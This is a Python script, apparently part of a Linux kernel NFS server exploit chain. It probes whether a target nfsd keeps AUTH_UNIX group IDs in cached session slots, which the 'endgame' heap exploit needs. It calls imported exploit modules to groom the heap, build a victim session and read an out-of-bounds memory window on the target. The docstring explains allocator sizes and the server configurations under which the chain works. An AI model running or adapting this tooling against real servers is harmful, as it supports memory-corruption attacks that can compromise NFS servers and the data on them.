#!/usr/bin/env python3
"""probe_gid_preservation.py -- does the target keep AUTH_UNIX wire gids?

The endgame's bait is a 14-gid AUTH_UNIX credential: svcauth_unix_accept()
allocates groups_alloc(14) (a 64-byte, 64-aligned group_info) and
nfsd4_store_cache_entry()/copy_cred() copies it into a cached session slot.

On a server whose auth.unix.gid cache is served by a userspace listener
(rpc.mountd or rpc.idmapd - any normal nfs-server), svcauth_unix_set_client()
runs for every non-NULL nfsd RPC and REPLACES rq_cred.cr_group_info with the
server's cached groups for cr_uid.  For a uid that has no local groups this is
groups_alloc(0): a kmalloc-8 object with ngroups=0.  copy_cred() stores that
instead, so the kmalloc-64 triplet the endgame needs can never exist.  When no
listener holds /proc/net/rpc/auth.unix.gid/channel, cache_check() returns
-ENOENT and the wire gids survive (the configuration in which the chain was
developed).

This probe builds ONE victim with the real exploit code (fill96 + 42-slot
CREATE_SESSION + 14-gid primes + mark discovery + re-prime), reads back one
armed OOB window, and counts how many visible slot creds point at a 64-byte
(64-aligned) group_info.  A healthy target returns nearly all of them; a
replaced target returns ~1/8 of them (chance).

Usage (inside the lab VM, as root for --kc):
    sudo -n python3 probe_gid_preservation.py 10.0.3.50 2049 [--kc]

Exit: 0 preserved/inconclusive, 2 gids replaced, 3 probe error.
"""
import os
import sys
import time

HOST = sys.argv[1] if len(sys.argv) > 1 else os.environ.get("TF_HOST",
                                                            "10.0.3.50")
PORT = int(sys.argv[2] if len(sys.argv) > 2 else os.environ.get("TF_PORT",
                                                               "2049"))
KC = "--kc" in sys.argv or os.environ.get("TF_KC", "0") in ("1", "yes", "true")
os.environ["TF_KC"] = "1" if KC else "0"
os.environ.setdefault("TF_QUIET", "0")
os.environ.setdefault("BOOT_ID", "gp%d" % int(time.time()))
os.environ.setdefault("TF_LIVE_JSONL",
                      "/tmp/tf2_gid_preflight_%s.jsonl" % os.environ["BOOT_ID"])
os.environ.setdefault("TF_PREFLIGHT", "1")
# tf2_endgame2 reads host/port/mode at import time.
sys.argv = [sys.argv[0], HOST, str(PORT), "endgame"]

HERE = os.path.dirname(os.path.abspath(__file__))
for p in (HERE, os.path.dirname(HERE), os.path.join(HERE, "legacy")):
    if p not in sys.path:
        sys.path.insert(0, p)

import tf2_endgame2 as T                                      # noqa: E402
import zf_exploit3 as Z                                       # noqa: E402


def main():
    print("[*] gid-preservation probe %s:%d kc=%s fill=%d"
          % (HOST, PORT, T.KCX.on, T.FILL), flush=True)
    ch = T._new_chain()
    try:
        ch.fill96(why="before the gid probe")
        sid = T.build_victim(ch, None, index=90)
        offmap, blob, info = T.wire_map(ch, sid)
        if offmap is None:
            raise RuntimeError("no wire map: %s" % (info,))
        ch.map_offsets(sid, offmap)
        ot = info.get("anchor_off")
        if ot is None:
            raise RuntimeError("no anchor: %s" % (info,))
        v = T.gid_census(ch, blob, offmap, ot, sid)
    except Exception as exc:                                   # noqa: BLE001
        print("[!] probe error: %s" % exc, flush=True)
        return 3
    print("[*] candidates=%d aligned64=%d triplets=%d ngroups=%s"
          % (v["candidates"], v["aligned"], v["triplets"], v["ngroups"]),
          flush=True)
    if v.get("blocked"):
        print("[REPLACED] the server discarded the AUTH_UNIX wire gids",
              flush=True)
        print("[REPLACED] ngroups sample: %s (expected %d)"
              % (v["ngroups"], T.C2.NGIDS), flush=True)
        return 2
    if v["candidates"] < 4:
        print("[INCONCLUSIVE] only %d visible cred(s) in the window"
              % v["candidates"], flush=True)
        return 0
    print("[PRESERVED] wire group_infos reached the cached slots", flush=True)
    return 0


if __name__ == "__main__":
    sys.exit(main())
